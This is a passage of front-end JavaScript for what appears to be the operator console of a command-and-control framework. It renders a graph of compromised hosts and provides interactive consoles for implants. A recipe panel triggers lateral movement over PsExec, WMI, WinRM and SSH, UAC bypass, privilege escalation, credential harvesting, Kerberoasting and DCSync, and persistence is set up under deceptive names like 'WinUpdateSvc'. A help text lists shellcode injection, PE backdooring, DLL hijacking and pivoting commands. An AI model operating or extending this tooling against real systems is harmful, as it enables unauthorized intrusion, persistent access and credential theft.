      const o    = nd.obj, p = posOf(o.id), dead = o.isDead, priv = isPrivileged(o);
      const isJumpRelated = jumpEdgeSet.size > 0 &&
        [...jumpEdgeSet].some(k => k.startsWith(o.id + ':') || k.endsWith(':' + o.id));
      html += `<g class="gnode${dead ? ' dead' : ''}" data-id="${esc(o.id)}" transform="translate(${p.x},${p.y})" style="cursor:grab">`;
      html += '<rect x="-30" y="-34" width="60" height="94" fill="transparent"/>';
      if (o.id === activeInteractId)
        html += '<rect x="-33" y="-33" width="66" height="64" rx="4" fill="none" stroke="#35c46b" stroke-width="1.5" stroke-dasharray="5 4"/>';
      else if (isJumpRelated)
        html += '<rect x="-33" y="-33" width="66" height="64" rx="4" fill="none" stroke="#f5a623" stroke-width="1.2" stroke-dasharray="6 4" opacity="0.65"/>';
      html += `<image href="${osIconHref(o.os, priv, dead)}" x="-26" y="-26" width="52" height="52" pointer-events="none"/>`;
      const user = shortUser(o.username) + (priv && !dead ? ' *' : '');
      const l2   = `${o.hostname || o.id.slice(0, 6)}${o.pid ? ' @ ' + o.pid : ''}`;
      const lc   = dead ? 'var(--muted)' : (priv ? 'var(--accent)' : 'var(--text)');
      html += `<text y="40" text-anchor="middle" fill="${lc}" font-size="10" font-weight="bold" font-family="var(--font)" pointer-events="none">${esc(user)}</text>`;
      html += `<text y="51" text-anchor="middle" fill="var(--muted)" font-size="8.5" font-family="var(--mono)" pointer-events="none">${esc(l2)}</text>`;
      if (dead) html += '<text y="-30" text-anchor="middle" fill="var(--muted)" font-size="8" font-weight="bold" font-family="var(--mono)" pointer-events="none">DEAD</text>';
      html += '</g>';
    });

    html += '</g>';
    svg.innerHTML = html;

    const byId = {}; nodes.forEach(nd => byId[nd.obj.id] = nd);
    svg.querySelectorAll('.gnode').forEach(el => {
      const nd = byId[el.dataset.id];
      if (nd && !nd.obj.isDead) el.addEventListener('dblclick', () => openInteract(nd.kind, nd.obj));
    });
    setupGraphInteraction(svg);
  } catch (err) { console.error('renderGraph failed:', err); }
}

// setupGraphInteraction wires node drag, canvas pan and wheel zoom.
// Guards with svg._wired so it only sets up once per SVG lifetime.
// Call svg._wired = false before renderGraph() when you need a fresh setup (e.g. resetGraph).
function setupGraphInteraction(svg) {
  if (svg._wired) return;
  svg._wired = true;
  let mode = null, dragId = null, startX = 0, startY = 0, origX = 0, origY = 0;

  const applyView = () => {
    const root = document.getElementById('g-root');
    if (root) root.setAttribute('transform', `translate(${graphView.tx},${graphView.ty}) scale(${graphView.scale})`);
  };
  const posOf = id => graphDrag[id] || graphPos[id] || (svg._layout && svg._layout[id]) || { x: (svg._fwX||74) + 200, y: svg._fwY || 0 };

  svg.addEventListener('mousedown', e => {
    const nodeEl = e.target.closest('.gnode');
    startX = e.clientX; startY = e.clientY;
    if (nodeEl) {
      mode = 'node'; dragId = nodeEl.dataset.id;
      const pp = posOf(dragId); origX = pp.x; origY = pp.y;
      nodeEl.style.cursor = 'grabbing';
    } else {
      mode = 'pan'; origX = graphView.tx; origY = graphView.ty;
      svg.style.cursor = 'grabbing';
    }
    e.preventDefault();
  });

  document.addEventListener('mousemove', e => {
    if (!mode) return;
    if (mode === 'node') {
      const dx = (e.clientX - startX)/graphView.scale, dy = (e.clientY - startY)/graphView.scale;
      const nx = origX + dx, ny = origY + dy;
      graphDrag[dragId] = { x: nx, y: ny };
      const g = svg.querySelector(`.gnode[data-id="${CSS.escape(dragId)}"]`);
      if (g) g.setAttribute('transform', `translate(${nx},${ny})`);
      (graphEdges || []).forEach(ed => {
        if (ed.from !== dragId && ed.to !== dragId) return;
        const src = ed.from === '__fw__' ? { x: svg._fwX, y: svg._fwY } : posOf(ed.from), tgt = posOf(ed.to);
        const el = document.getElementById(`ge-${ed.from}-${ed.to}`);
        if (el) el.setAttribute('d', edgeD(src, tgt, ed.from === '__fw__' ? 48 : 46, 46));
      });
    } else if (mode === 'pan') {
      graphView.tx = origX + (e.clientX - startX);
      graphView.ty = origY + (e.clientY - startY);
      applyView();
    }
  });

  document.addEventListener('mouseup', () => {
    if (mode === 'pan') svg.style.cursor = '';
    if (mode === 'node' && dragId) {
      const g = svg.querySelector(`.gnode[data-id="${CSS.escape(dragId)}"]`); if (g) g.style.cursor = 'grab';
      // Persist the dragged position so it survives refresh / reconnect.
      if (graphDrag[dragId]) { graphPos[dragId] = { ...graphDrag[dragId] }; saveState(); }
    }
    mode = null; dragId = null;
  });

  svg.addEventListener('wheel', e => {
    e.preventDefault();
    const rect = svg.getBoundingClientRect();
    const mx = e.clientX - rect.left, my = e.clientY - rect.top;
    const factor = e.deltaY < 0 ? 1.12 : 1/1.12;
    const ns = Math.min(3, Math.max(0.3, graphView.scale * factor));
    graphView.tx = mx - (mx - graphView.tx) * (ns/graphView.scale);
    graphView.ty = my - (my - graphView.ty) * (ns/graphView.scale);
    graphView.scale = ns;
    applyView();
  }, { passive: false });
}

// Reset the graph layout/view to its default.
// Clears all dragged positions, resets pan/zoom, and forces interaction re-init.
function resetGraph() {
  for (const k in graphPos)  delete graphPos[k];
  for (const k in graphDrag) delete graphDrag[k];
  graphView  = { tx: 0, ty: 0, scale: 1 };
  graphCenter = null;
  saveState();               // persist the cleared layout so it sticks
  // Do NOT reset svg._wired — the pan/drag/zoom listeners are delegated on the
  // svg/document and survive re-renders. Re-wiring would stack duplicate handlers.
  renderGraph();             // re-renders with cleared drags + reset pan/zoom
  toast('ok', 'Graph layout reset');
}

// ── Context menu ───────────────────────────────────────────────────────────
const ctxMenu = document.getElementById('ctx-menu');
function showCtx(e, kind, obj) {
  e.preventDefault(); activeCtxAgent = { kind, obj };
  ctxMenu.style.left = Math.min(e.clientX, window.innerWidth-160)+'px';
  ctxMenu.style.top = Math.min(e.clientY, window.innerHeight-100)+'px';
  ctxMenu.classList.remove('hidden');
}
document.addEventListener('click', () => ctxMenu.classList.add('hidden'));
document.getElementById('ctx-interact').addEventListener('click', () => { if (activeCtxAgent) openInteract(activeCtxAgent.kind, activeCtxAgent.obj); });
document.getElementById('ctx-integrity').addEventListener('click', async () => {
  if (!activeCtxAgent) return;
  const { kind, obj } = activeCtxAgent;
  if (kind !== 'session') return toast('info', 'Integrity check needs an interactive session (for a beacon, run getprivs in its console)');
  if (!(obj.os || '').toLowerCase().includes('windows')) return toast('info', 'Integrity levels are a Windows concept');
  toast('info', `Checking integrity of ${obj.hostname}...`);
  const r = await App().GetPrivs(obj.id).catch(() => null);
  if (!r || !r.integrity) return toast('err', 'getprivs failed (needs a live Windows session)');
  integrityMap[obj.id] = r.integrity;
  saveState();
  const label = integrityLabel(obj) || r.integrity;
  toast(isPrivileged(obj) ? 'ok' : 'info', `${obj.hostname}: ${label} integrity`);
  renderTable();
  if (!document.getElementById('graph-view').classList.contains('hidden')) renderGraph();
});
document.getElementById('ctx-rename').addEventListener('click', async () => {
  if (!activeCtxAgent || activeCtxAgent.kind !== 'session') return;
  const n = await uiPrompt('New name:', activeCtxAgent.obj.name || ''); if (!n) return;
  await App().RenameSession(activeCtxAgent.obj.id, n)
    .then(() => toast('ok', 'Session renamed'))
    .catch(e => toast('err', 'Rename failed: ' + e));
  refreshAgents();
});
document.getElementById('ctx-kill').addEventListener('click', async () => {
  if (!activeCtxAgent) return;
  const { kind, obj } = activeCtxAgent;
  if (!(await uiConfirm(`Kill ${kind} on ${obj.hostname || obj.id}?`, { title: 'Kill agent', okLabel: 'Kill', danger: true }))) return;
  const call = kind === 'session' ? App().KillSession(obj.id) : App().KillBeacon(obj.id);
  await call
    .then(() => toast('ok', `Killed ${kind} ${obj.hostname || ''}`.trim()))
    .catch(e => toast('err', 'Kill failed: ' + e));
  refreshAgents();
});

// ── Interaction panel ──────────────────────────────────────────────────────
function openInteract(kind, obj) {
  const id = obj.id;
  if (openTabs[id]) { activateTab(id); return; }
  openTabs[id] = { kind, obj };
  document.getElementById('empty-interact')?.remove();
  // Create tab
  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = id;
  tab.innerHTML = `<span data-no-i18n>[${kind.slice(0,3)}] ${esc(obj.hostname||obj.id.slice(0,6))}</span><span class="close-x" data-cid="${id}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(id); });
  document.getElementById('interact-tabs').appendChild(tab);

  // Create panel
  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${id}`;
  const promptStr = `${shortUser(obj.username)}@${obj.hostname||'?'} :>`;
  const helpText = kind === 'beacon'
    ? `[beacon] ${obj.id.slice(0,8)} - ${obj.hostname} (${obj.os}/${obj.arch}) - ${obj.username}\n` +
      `[info] Interval: ${fmtDur(obj.interval)} | Jitter: ${fmtDur(obj.jitter)}\n` +
      `[info] Commands are queued and execute on next check-in.\n` +
      `[info] Type 'help' for available commands.\n`
    : `[session] ${obj.id.slice(0,8)} - ${obj.hostname} (${obj.os}/${obj.arch}) - ${obj.username}\n` +
      `[info] Interactive session. Commands execute immediately.\n` +
      `[info] Type 'help' for available commands.\n`;
  panel.innerHTML = `
    <div class="console-script-bar" id="csb-${id}">
      <div class="csb-header">
        <div class="csb-title">
          <span class="csb-badge">SCRIPTS</span>
          <span class="csb-target">Pivot: ${esc(obj.hostname || obj.id.slice(0,8))} (${obj.os}/${obj.arch})</span>
        </div>
        <div class="csb-cats" id="csb-cats-${id}"></div>
        <button class="csb-toggle-btn" id="csb-toggle-${id}">Hide Scripts</button>
      </div>
      <div class="csb-body" id="csb-body-${id}">
        <div class="csb-grid" id="csb-recipes-${id}"></div>
        <div class="csb-card" id="csb-card-${id}" style="display:none">
          <div class="csb-card-header">
            <h4 id="csb-card-title-${id}"></h4>
            <p id="csb-card-desc-${id}"></p>
          </div>
          <div class="csb-form-grid" id="csb-form-${id}"></div>
          <div class="csb-actions">
            <button class="csb-btn csb-btn-preview" id="csb-btn-prev-${id}">Preview / Dry-Run</button>
            <button class="csb-btn csb-btn-exec" id="csb-btn-exec-${id}">Execute Recipe</button>
          </div>
        </div>
      </div>
    </div>
    <div class="console-out" id="cout-${id}"><span class="info">${esc(helpText)}</span></div>
    <div class="console-in"><span class="console-prompt">${esc(promptStr)} </span><input class="console-input" id="cinp-${id}" placeholder="type a command..." autocomplete="off"/></div>
  `;
  document.getElementById('interact-panels').appendChild(panel);
  // Wire input
  const inp = document.getElementById(`cinp-${id}`);
  const hist = []; let hIdx = -1;
  inp.addEventListener('keydown', e => {
    if (e.key === 'Enter') { runAgentCmd(kind, id, inp, hist); hIdx = -1; }
    if (e.key === 'ArrowUp') { if (hIdx < hist.length-1) { hIdx++; inp.value = hist[hIdx]; } e.preventDefault(); }
    if (e.key === 'ArrowDown') { if (hIdx > 0) { hIdx--; inp.value = hist[hIdx]; } else { hIdx=-1; inp.value=''; } e.preventDefault(); }
  });
  attachConsoleScriptManager(id, kind, obj);
  activateTab(id);
}

function attachConsoleScriptManager(id, kind, obj) {
  const catsEl = document.getElementById(`csb-cats-${id}`);
  const gridEl = document.getElementById(`csb-recipes-${id}`);
  const cardEl = document.getElementById(`csb-card-${id}`);
  const cardTitle = document.getElementById(`csb-card-title-${id}`);
  const cardDesc = document.getElementById(`csb-card-desc-${id}`);
  const formEl = document.getElementById(`csb-form-${id}`);
  const btnPrev = document.getElementById(`csb-btn-prev-${id}`);
  const btnExec = document.getElementById(`csb-btn-exec-${id}`);
  const toggleBtn = document.getElementById(`csb-toggle-${id}`);
  const csbBody = document.getElementById(`csb-body-${id}`);

  let activeCat = 'All';
  let activeScript = null;
  let allScriptList = [];

  toggleBtn?.addEventListener('click', () => {
    const isHidden = csbBody.style.display === 'none';
    csbBody.style.display = isHidden ? 'block' : 'none';
    toggleBtn.textContent = isHidden ? 'Hide Scripts' : 'Show Scripts';
  });

  App().ListScripts().then(scripts => {
    const targetOS = (obj.os || 'windows').toLowerCase();
    allScriptList = (scripts || []).filter(s => {
      if (!s.targetOS || s.targetOS === 'all') return true;
      return targetOS.includes(s.targetOS);
    });
    const cats = ['All'];
    allScriptList.forEach(s => { if (!cats.includes(s.category)) cats.push(s.category); });

    catsEl.innerHTML = cats.map(c => `<button class="csb-cat-tab ${c === 'All' ? 'active' : ''}" data-cat="${esc(c)}">${esc(c)}</button>`).join('');
    catsEl.querySelectorAll('.csb-cat-tab').forEach(tb => {
      tb.addEventListener('click', () => {
        catsEl.querySelectorAll('.csb-cat-tab').forEach(x => x.classList.remove('active'));
        tb.classList.add('active');
        activeCat = tb.dataset.cat;
        renderRecipes();
      });
    });

    renderRecipes();
  }).catch(() => {});

  function renderRecipes() {
    gridEl.innerHTML = '';
    const filtered = activeCat === 'All' ? allScriptList : allScriptList.filter(s => s.category === activeCat);
    filtered.forEach(s => {
      const btn = document.createElement('button');
      btn.className = `csb-recipe-btn ${activeScript && activeScript.method === s.method ? 'active' : ''}`;
      const attckBadge = s.attck ? `<span class="badge-attck" data-no-i18n>${esc(s.attck)}</span>` : '';
      const opsecClass = (s.opsec || 'low').toLowerCase();
      const opsecBadge = s.opsec ? `<span class="badge-opsec opsec-${opsecClass}" data-no-i18n>${esc(s.opsec)}</span>` : '';
      btn.innerHTML = `<span>${esc(s.name)}</span> ${attckBadge} ${opsecBadge}`;
      btn.title = s.description;
      btn.addEventListener('click', () => selectRecipe(s));
      gridEl.appendChild(btn);
    });
  }

  function selectRecipe(s) {
    activeScript = s;
    renderRecipes();

    const attckBadge = s.attck ? `<span class="badge-attck" data-no-i18n>${esc(s.attck)}</span>` : '';
    const opsecClass = (s.opsec || 'low').toLowerCase();
    const opsecBadge = s.opsec ? `<span class="badge-opsec opsec-${opsecClass}"><span data-no-i18n>${esc(s.opsec)}</span> <span>Noise</span></span>` : '';
    cardTitle.innerHTML = `${esc(s.name)} ${attckBadge} ${opsecBadge}`;
    cardDesc.textContent = s.description;

    formEl.innerHTML = '';
    if (s.params && s.params.length > 0) {
      s.params.forEach(p => {
        const field = document.createElement('div');
        let inputHtml = '';
        if (p.type === 'select') {
          const optsHtml = (p.options || []).map(o => `<option value="${esc(o)}" ${o === p.default ? 'selected' : ''} data-no-i18n>${esc(o)}</option>`).join('');
          inputHtml = `<select id="csb-f-${id}-${esc(p.name)}" class="scr-input">${optsHtml}</select>`;
        } else {
          const inputType = p.type === 'password' ? 'password' : (p.type === 'number' ? 'number' : 'text');
          const val = p.default || '';
          const ph = p.placeholder || '';
          inputHtml = `<input id="csb-f-${id}-${esc(p.name)}" type="${inputType}" class="scr-input" value="${esc(val)}" placeholder="${esc(ph)}" />`;
        }
        field.innerHTML = `<label style="color:var(--muted);font-size:10.5px;font-weight:600;text-transform:uppercase">${esc(p.label)} ${p.required ? '<span style="color:var(--accent)">*</span>' : ''}</label>${inputHtml}`;
        formEl.appendChild(field);
      });
    } else {
      formEl.innerHTML = `<div style="color:var(--muted);font-size:11px;grid-column:1/-1">No extra parameters needed. Click Preview or Execute to run recipe on <b data-no-i18n>${esc(obj.hostname || id.slice(0,8))}</b>.</div>`;
    }

    cardEl.style.display = 'block';
  }

  function getParams() {
    if (!activeScript) return {};
    const map = {};
    if (activeScript.params) {
      activeScript.params.forEach(p => {
        const el = document.getElementById(`csb-f-${id}-${p.name}`);
        if (el) map[p.name] = el.value;
      });
    }
    return map;
  }

  btnPrev?.addEventListener('click', async () => {
    if (!activeScript) return;
    btnPrev.disabled = true;
    appendOut(id, `[*] Generating preview for recipe: ${activeScript.name}...`, 'pending');
    try {
      const pmap = getParams();
      const res = await App().ScriptPreview(id, activeScript.method, pmap);
      if (res.error) {
        appendOut(id, `[error] ${res.error}`, 'err', true);
      } else {
        appendOut(id, res.output, 'info', true);
      }
    } catch (e) {
      appendOut(id, `[error] ${e}`, 'err', true);
    }
    btnPrev.disabled = false;
  });

  btnExec?.addEventListener('click', async () => {
    if (!activeScript) return;
    btnExec.disabled = true;
    const method = activeScript.method;
    const pmap = getParams();

    appendOut(id, `[*] Executing script recipe: ${activeScript.name}...`, 'pending');
    let result;
    try {
      switch (method) {
        case 'ScriptSpawnLocal':
          result = await App().ScriptSpawnLocal(id, pmap.targetOS || 'windows', pmap.arch || 'amd64', pmap.profileName || '');
          if (!result.error) renderGraph();
          break;
        case 'ScriptSSHDeploy':
          result = await App().ScriptSSHDeploy(id, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '', pmap.beaconPath || '');
          if (!result.error) { recordJump(id, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptSpawnLinux':
          result = await App().ScriptSpawnLinux(id, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '', pmap.listenerURL || '');
          if (!result.error) { recordJump(id, pmap.targetHost); renderGraph(); }
          break;
        case 'ScriptSSHExecSimple':
          result = await App().ScriptSSHExecSimple(id, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '', pmap.command || 'id');
          break;
        case 'ScriptSSHCheck':
          result = await App().ScriptSSHCheck(id, pmap.targetHost || '', parseInt(pmap.targetPort) || 22, pmap.user || 'root', pmap.pass || '');
          break;
        case 'ScriptSpawnWindows':
          result = await App().ScriptSpawnWindows(id, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.listenerURL || '');
          break;
        case 'ScriptPsExec':
          result = await App().ScriptPsExec(id, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.beaconPath || '');
          break;
        case 'ScriptWMIExec':
          result = await App().ScriptWMIExec(id, pmap.targetHost || '', 135, pmap.user || 'Administrator', pmap.pass || '', pmap.command || 'whoami');
          break;
        case 'ScriptWinRMExec':
          result = await App().ScriptWinRMExec(id, pmap.targetHost || '', 5985, pmap.user || 'Administrator', pmap.pass || '', pmap.command || 'whoami; hostname');
          break;
        case 'ScriptSCDeploy':
          result = await App().ScriptSCDeploy(id, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.beaconPath || '');
          break;
        case 'ScriptSMBUploadExec':
          result = await App().ScriptSMBUploadExec(id, pmap.targetHost || '', 445, pmap.user || 'Administrator', pmap.pass || '', pmap.beaconPath || '');
          break;
        case 'ScriptPrivescCheck':
          result = await App().ScriptPrivescCheck(id);
          break;
        case 'ScriptSudoExploit':
          result = await App().ScriptSudoExploit(id, pmap.method || 'find');
          break;
        case 'ScriptWinPrivescCheck':
          result = await App().ScriptWinPrivescCheck(id);
          break;
        case 'ScriptTokenImpersonate':
          result = await App().ScriptTokenImpersonate(id, pmap.targetUser || '');
          break;
        case 'ScriptGetSystem':
          result = await App().ScriptGetSystem(id, pmap.profile || '');
          break;
        case 'ScriptUACBypass':
          result = await App().ScriptUACBypass(id, pmap.beaconPath || '');
          break;
        case 'ScriptPersistCron':
          result = await App().ScriptPersistCron(id, pmap.cronLine || '');
          break;
        case 'ScriptPersistSSHKey':
          result = await App().ScriptPersistSSHKey(id, pmap.pubKey || '', pmap.targetUser || 'root');
          break;
        case 'ScriptPersistSystemd':
          result = await App().ScriptPersistSystemd(id, pmap.serviceName || 'system-update', pmap.execPath || '/tmp/.svc');
          break;
        case 'ScriptPersistRegRun':
          result = await App().ScriptPersistRegRun(id, pmap.beaconPath || '', pmap.name || 'SecurityUpdate');
          break;
        case 'ScriptPersistSchedTask':
          result = await App().ScriptPersistSchedTask(id, pmap.beaconPath || '', pmap.taskName || '');
          break;
        case 'ScriptPersistService':
          result = await App().ScriptPersistService(id, pmap.beaconPath || '', pmap.svcName || 'WinUpdateSvc');
          break;
        case 'ScriptPersistWMI':
          result = await App().ScriptPersistWMI(id, pmap.beaconPath || '');
          break;
        case 'ScriptPersistStartup':
          result = await App().ScriptPersistStartup(id, pmap.beaconPath || '');
          break;
        case 'ScriptHarvestCreds':
          result = await App().ScriptHarvestCreds(id);
          break;
        case 'ScriptWinHarvestCreds':
          result = await App().ScriptWinHarvestCreds(id);
          break;
        case 'ScriptKerberoast':
          result = await App().ScriptKerberoast(id);
          break;
        case 'ScriptDCSync':
          result = await App().ScriptDCSync(id);
          break;
        case 'ScriptNetworkScan':
          result = await App().ScriptNetworkScan(id, pmap.subnet || '192.168.50', pmap.ports || '22 445 3306 2375 3000');
          break;
        case 'ScriptADEnum':
          result = await App().ScriptADEnum(id);
          break;
        case 'ScriptWinLocalEnum':
          result = await App().ScriptWinLocalEnum(id);
          break;
        default:
          result = { error: 'Unknown script: ' + method, guiError: true };
      }
    } catch (e) {
      result = { error: String(e) };
    }

    btnExec.disabled = false;
    if (result.error) {
      appendOut(id, `[error] ${result.error}${result.output ? '\n' + result.output : ''}`, 'err', !result.guiError || !!result.output);
    } else {
      appendOut(id, result.output || '[+] Done', 'ok', !!result.output);
    }
  });
}

function activateTab(id) {
  document.querySelectorAll('.interact-tab').forEach(t => t.classList.toggle('active', t.dataset.tid === id));
  document.querySelectorAll('.interact-panel').forEach(p => p.classList.toggle('active', p.id === `ip-${id}`));
  // The tab already shows the hostname — the label shows only the extra detail
  // (user · os/arch) so the name isn't repeated twice in the bar.
  const t = openTabs[id], label = document.getElementById('interact-label');
  activeInteractId = (t && t.obj) ? id : null;   // only real agents have notes
  document.getElementById('notes-btn')?.classList.toggle('hidden', !activeInteractId);
  if (label) label.textContent = '';             // tab already shows the agent; no extra label
  document.getElementById(`cinp-${id}`)?.focus();
}
function closeTab(id) {
  const t = openTabs[id];
  // Tear down an interactive shell's tunnel + event listeners on close.
  if (t && t.kind === 'shell') {
    flushShellDecoder(t.tid);
    App().StopInteractiveShell(t.tid).catch(()=>{});
    if (window.runtime) { window.runtime.EventsOff(t.evtOut); window.runtime.EventsOff(t.evtClose); }
  }
  if (t && typeof t.onClose === 'function') t.onClose();
  delete openTabs[id];
  document.querySelector(`.interact-tab[data-tid="${id}"]`)?.remove();
  document.getElementById(`ip-${id}`)?.remove();
  const first = document.querySelector('.interact-tab');
  if (first) activateTab(first.dataset.tid);
  else {
    activeInteractId = null;
    document.getElementById('notes-btn')?.classList.add('hidden');
  }
}

// ── Command execution ──────────────────────────────────────────────────────
const HELP_TEXT = `
Core commands (session & beacon):
  help                       Show this help
  info                       Show agent info
  clear                      Clear the console
  shell <cmd>                Run a command in the OS shell (raw text works too)
  shell -i  (or  pty)        Open a real-time interactive shell (session only)
  execute <path> [args]      Run a program directly (no shell wrapper)
  execute children           List tracked background execute children
  grep [-r] <pattern> <path> Search file contents on the target
  mount                      List mounted drives/filesystems
  memfiles [list|add|rm <fd>]  Anonymous in-memory files
  ssh <user>@<host>[:port] [-p <pass>] <cmd>   Run a command over SSH from the implant
  ps                         List processes
  ls [path]                  List files (uses current dir)
  cd <path>                  Change working directory
  pwd                        Show current directory
  download <remote> [local]  Download a file (2nd arg = local path, else dialog)
  upload <local> <remote>    Upload a local file to the target (or 'upload' for dialog)
  cat <remote>               Print a remote text file
  mkdir <path>               Create a directory
  rm <path>                  Remove a file/dir
  mv <src> <dst>             Move/rename a file
  cp <src> <dst>             Copy a file
  screenshot                 Capture the desktop
  netstat                    Network connections
  ifconfig                   Network interfaces
  env / getenv <name>        Environment variables
  setenv <K> <V>             Set an env var
  unsetenv <K>               Unset an env var
  reg query|read|write|read-hive ...   Windows registry (HKLM/HKCU/...)
  whoami                     Current token owner
  getprivs                   Token privileges (Windows)
  procdump <pid>             Dump process memory
  kill <pid>                 Terminate a remote process
  loot [add <file>|fetch <id>|rename <id> <name>|rm <id>]  Manage the shared loot store

  chmod <path> <mode>        Change file mode (e.g. 0755)
  chown <path> <uid> <gid>   Change file owner

Privilege / execution (session only):
  getsystem <profile> [proc] Escalate to SYSTEM via an implant profile
  make-token <dom> <u> <p>   Create a token from credentials
  impersonate <user>         Impersonate a logged-on user
  rev2self                   Drop an impersonated token
  runas -u <u> [-p <p>] <prog> [args]   Run a program as another user
  migrate <pid> <profile>    Migrate the implant into another process
  execute-assembly <local.exe> [args]   Run a .NET assembly (path or dialog)
  execute-shellcode <local.bin> [pid]   Inject shellcode (path or dialog)
  sideload <local.dll> [args]           Sideload a DLL/.so (path or dialog)
  spawndll <local.dll> [args]           Reflectively load a DLL (path or dialog)
  extensions                            List installed + loaded extensions/BOFs
  ext <command> [args...]               Run an extension/BOF (e.g. ext sa-whoami)
  wasm [list|register <f> [name]|exec <name> [args]]   WASM extensions
  execute-windows [-t][-H][--ppid <pid>] <path> [args]  Execute w/ token/PPID spoof (Windows)
  ping                                  Round-trip liveness check (session)
  wg-forwarders / wg-list-socks         List active WireGuard forwarders / socks
  close                                 Gracefully close this session
  backdoor <remote_pe> <profile>        Backdoor an on-disk PE with an implant
  dllhijack <ref_dll> <target> <profile>  Plant a hijacking DLL
  msf <payload> <lhost> <lport>         Run a Metasploit payload in-process
  msf-inject <payload> <lhost> <lport> <pid>  Inject an msf payload into a PID

Pivoting / tunneling (session only):
  socks start <port>|stop|status
  portfwd add <lport> <rhost> <rport> | rm <lport> | list
  rportfwd add <bindport> <fwdhost> <fwdport> | rm <id> | list
  wg-portfwd add <lport> <rhost:port> | rm <id>   (WireGuard implants)
  wg-socks <port> | stop <id>                      (WireGuard implants)
  pivot  start tcp|pipe <bind> | stop <id> | list
  services [detail|start|stop|remove <name>]   Windows services (list / inspect / manage)

Beacon only:
  tasks                      Show the beacon task queue
  tasks fetch <id>           Show the complete task result and output
  tasks cancel <id>          Cancel a queued task before it is sent
  reconfig <interval> <jitter>   Change the beacon check-in interval (seconds)
  interactive                Open an interactive session from this beacon
  (all commands are queued and run on next check-in)

Scripts (session & beacon — auto-generate + deploy):
  spawn <os> <arch> <profile>                             Spawn new beacon on CURRENT host (no creds needed)
                                                          e.g. spawn windows x64 my-http-profile
                                                          e.g. spawn linux x64 my-mtls-profile
  spawn linux <user>@<host> [-p <pass>] <profile>         Generate + deploy to remote via SSH
  spawn windows <user>@<host> [-p <pass>] <profile>       Generate + deploy to remote via PsExec
  jump ssh <user>@<host> [-p <pass>] <profile>            Alias for remote spawn linux
  jump psexec <user>@<host> [-p <pass>] <profile>         Alias for remote spawn windows
  jump winrm <user>@<host> [-p <pass>] <cmd>              Execute via WinRM
  jump wmi <user>@<host> [-p <pass>] <cmd>                Execute via WMI
  privesc-check                  Enumerate privilege escalation vectors
  harvest                        Search for credentials, keys, tokens
  ad-enum                        Enumerate Active Directory (domain info, admins, SPNs)
  local-enum                     Local system enumeration (whoami, admins, AV, network)
  kerberoast                     Request TGS tickets for offline cracking
  persist cron <line>            Add cron persistence
  persist reg <name> <path>      Add registry Run key persistence
  persist schtask <name> <path>  Add scheduled task persistence
  persist service <name> <path>  Install as Windows service
  scan <subnet> [ports]          Port scan from implant (e.g. scan 192.168.50 22,445,3306)

  NOTE: Create profiles first in Profiles panel or Server console:
    profiles new --mtls 10.10.10.1:8443 --os windows --arch amd64 --beacon --name win-mtls
    profiles new --http 10.10.10.1:8080 --os linux --arch amd64 --beacon --name lin-http
`.trim();

// Split a command line into tokens, respecting single/double quotes so a quoted
// argument (e.g. execute cmd.exe /c "net user X /add && ...") stays one token.
function tok(s) {
  const out = [], re = /"([^"]*)"|'([^']*)'|(\S+)/g; let m;
  while ((m = re.exec(s)) !== null) out.push(m[1] !== undefined ? m[1] : (m[2] !== undefined ? m[2] : m[3]));
  return out;
}

async function runAgentCmd(kind, id, inp, hist) {
  const raw = inp.value.trim(); if (!raw) return;
  hist.unshift(raw); inp.value = '';
  appendOut(id, raw, 'cmd');
  inp.disabled = true;
  try {
    await dispatchCmd(kind, id, raw);
  } catch (e) {
    appendOut(id, `[error] ${e}`, 'err', true);
  } finally {
    inp.disabled = false; inp.focus();
  }
}

async function dispatchCmd(kind, id, raw) {
  const parts = tok(raw);
  const cmd = parts[0].toLowerCase();
  const args = parts.slice(1);
  const tab = openTabs[id] || {};

  // ── universal built-ins ──
  if (cmd === 'help') return appendOut(id, HELP_TEXT, 'info');
  if (cmd === 'clear') { const o = document.getElementById(`cout-${id}`); if (o) o.innerHTML = ''; return; }
  if (cmd === 'info') { const o = tab.obj; return appendOut(id, `ID: ${o.id}\nHost: ${o.hostname}\nUser: ${o.username}\nOS: ${o.os}/${o.arch}\nPID: ${o.pid}\nTransport: ${o.transport}\nRemote: ${o.remoteAddress}`, 'info'); }
  if (cmd === 'tasks' && kind === 'beacon') return handleBeaconTasks(id, args);
  if (cmd === 'execute' && (args[0] || '').toLowerCase() === 'children') return showExecuteChildren(id, kind);
  if (cmd === 'services' && kind === 'beacon') return appendOut(id, '[!] services requires an interactive session (not a beacon)', 'err');
  if ((cmd === 'shell' && (!args.length || args[0] === '-i')) || cmd === 'pty') {
    if (kind !== 'session') return appendOut(id, '[!] interactive shell requires a session (beacons are async). For a beacon use: shell <command>', 'err');
    return openInteractiveShell(id, tab.obj);
  }

  // ── beacons: queue command, then poll for the result (non-blocking) ──
  if (kind === 'beacon') {
    if (cmd === 'reconfig') {
      if (args.length < 2) return appendOut(id, 'usage: reconfig <interval_sec> <jitter_sec>', 'err');
      await App().ReconfigureBeacon(id, parseInt(args[0]), parseInt(args[1]));
      return appendOut(id, `[+] reconfigure queued — interval ${args[0]}s / jitter ${args[1]}s (applies on next check-in)`, 'ok');
    }
    if (cmd === 'interactive') {
      await App().InteractiveBeacon(id);
      return appendOut(id, '[+] interactive session requested — it will appear as a session on next check-in', 'ok');
    }
    const shellCmd = cmd === 'shell' ? args.join(' ') : raw;
    const r = await App().ExecuteBeaconCommandAsync(id, shellCmd).catch(e => ({ error: String(e) }));
    if (r.error) return appendOut(id, `[error] ${r.error}`, 'err');
    if (r.status === 'completed') {
      if (r.stdout) appendOut(id, r.stdout.trimEnd(), 'out', true);
      if (r.stderr) appendOut(id, r.stderr.trimEnd(), 'err', true);
      return;
    }
    if (r.taskId) {
      appendOut(id, `[*] task ${r.taskId.slice(0,8)} queued — polling for result...`, 'pending');
